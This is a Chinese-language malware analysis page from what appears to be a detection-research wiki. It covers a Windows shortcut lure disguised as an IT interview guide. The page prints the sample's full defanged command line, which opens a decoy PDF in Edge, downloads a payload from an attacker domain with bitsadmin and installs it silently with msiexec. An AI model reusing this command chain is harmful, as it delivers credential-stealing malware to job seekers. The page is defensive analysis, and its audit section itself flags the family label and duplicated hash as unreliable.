---
title: "Windows 2026-07 MetaStealer IT 面试指南双动作 LNK（前台 msedge 弹真指南 PDF + 后台同步窃密实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "MetaStealer-JobLure-LNK"
sha256: c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933
first_seen: "2026-07-15"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\c0b2ad27cbc88b9f\\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-LNK-Command-Execution", "Bitsadmin-Payload-Download", "MSI-Silent-Install"]
coercion_mechanisms: ["it-job-interview-guide-lure", "foreground-decoy-pdf-distraction"]
evasion_techniques: ["relative-path-cmd-masquerade", "bitsadmin-lolbin-download", "double-extension-msi-masquerade"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2026-07 MetaStealer IT 面试指南双动作 LNK（前台 msedge 弹真指南 PDF + 后台同步窃密实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933` |
| **归档 SHA-256（MalwareBazaar）** | `c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933` |
| **原始文件名 / 类型** | `IT-Job-Interview-Preparation-Guide.pdf.lnk` / `lnk`（`2,092` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Windows` / `MetaStealer-JobLure-LNK` |
| **首次捕获日期 / 情报标签** | `2026-07-15` / `lnk, metastealer` |
| **本地解包实样路径** | [c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c0b2ad27cbc88b9f/c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\c0b2ad27cbc88b9f\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk`) |
| **本地原始加密归档路径** | [c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip`) |
| **挂载父页面** | [[[事件] Lumma Stealer 2025全球感染39万台终端与微软多国联合捣毁2300域名案]] |

## 2. 实样深度逆向摘要

2026-07-15 实时捕获的面向开发者与 IT 求职者的定向社工实样 `IT-Job-Interview-Preparation-Guide.lnk`（`MetaStealer`）。样本通过相对路径 `..\..\..\WINDOWS\system32\cmd.exe` 启动双动作命令链：前台第一时间调用系统自带 **`msedge "hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf"`** 为求职者展示逼真的 IT 面试备考 PDF 消除怀疑，后台则同步从同一站点 **`hxxps://slot-send[.]pro/file/se...`** 下载运行 `MetaStealer`，针对性收割开发者本机浏览器 Cookie、SSH/云端凭据与加密钱包。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,092` 字节
- **提取网络指标（已去活）**：`hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf, hxxps://slot-send[.]pro/file/se`
- 同站双轨诱饵/载荷铁证：LNK 内 UTF-16LE 参数实测包含 `start msedge "hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf"` 及后台载荷地址 `hxxps://slot-send[.]pro/file/se...`。
- 精准瞄准高价值 IT 求职人群：复用与朝鲜 Lazarus 类似的招聘面试社工剧本，但背后为商业 MaaS 窃密木马 `MetaStealer`。

## 4. 真实诱导与攻击链还原

冒充招聘顾问发送“IT 面试备考指南”压缩包 -> 求职者双击内部 `.lnk` -> 前台 Edge 浏览器立刻打开真实 PDF 指南麻痹受害者 -> 后台无声拉取执行 `MetaStealer` 盗取全部浏览器保存密码与开发凭据。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.lnk` 指向 `cmd.exe /c` 且在同一命令行同时启动浏览器打开远程 PDF 与后台下载器直接静态判黑；`HSDR` 在 `cmd.exe` 同步触发浏览器展示与临时目录载荷执行时实时拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 为明文结构化格式，链接目标、参数串、工作目录与 SID 均已被字节级还原，SG 静态层证据充足，无需剔除。
- **落盘二进制精确校验**：`SHA-256 = c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/c0b2ad27cbc88b9f/c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk)

**实证复核摘要**：该样本为 2,092 字节 Windows 快捷方式，命令行字节完整可复现：以相对路径 `..\..\..\WINDOWS\system32\cmd[.]exe` 启动 cmd，先 `start msedge` 打开同名面试指南 PDF 作前台诱饵，再由 bitsadmin 从同一域名下载 `setup[.]pdf` 落盘 `%PUBLIC%\hkdpy7hf[.]0ev`，最后 `msiexec /qn` 静默安装。「诱饵—下载—静默安装」三要素均由 LNK 内真实字符串直接证实，样本自身不含假密码弹窗或网页凭据表单；MetaStealer 家族归属缺乏字节级证据，应视为外部情报标注。

**本地磁盘实测证据锚点**：
- LNK 2,092 字节，magic `4c00000001140200`；链接目标为相对路径 `..\..\..\WINDOWS\system32\cmd[.]exe`，工作目录 `C:\Windows\System32`，并内嵌用户 SID `S-1-5-21-3586622860-4293351538-3646477435-1000`。
- 命令行完整可见：`/c start msedge "hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf" && bitsadmin /transfer dl /download /priority high "hxxps://slot-send[.]pro/file/setup[.]pdf" "%PUBLIC%\hkdpy7hf[.]0ev" && msiexec /i "%PUBLIC%\hkdpy7hf[.]0ev" /qn && exit`，即前台打开诱饵 PDF、后台下载并静默安装。
- 下载 URL 路径为 `setup[.]pdf`，但落盘为 `%PUBLIC%\hkdpy7hf[.]0ev`，再以 `msiexec /i` 加 `/qn` 无界面安装；扩展名伪装与静默安装均由真实 UTF-16 字符串直接证实，尾部另附 `C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe` 绝对路径。

**自查纠偏记录（较旧版报告修正项）**：
- 原MD将家族标为 MetaStealer，但 LNK 字节中无家族标识、PID、C2 或配置数据，该归属无法由本地取证证实，只能视为外部情报标注。
- 原MD中归档 SHA-256 与实样 SHA-256 同值，属字段填写缺陷（zip 与 lnk 不可能同哈希）。
- 实际 LNK 目标为相对路径 `..\..\..\WINDOWS\system32\cmd.exe`（真值以 `![.][.]` 形式防误点记录），msedge 仅出现于命令行参数与尾部绝对路径字段，原MD以 msedge 为主语的叙述未区分目标路径与命令行伪装层。
<!-- CLAUDE_AUDIT_END -->
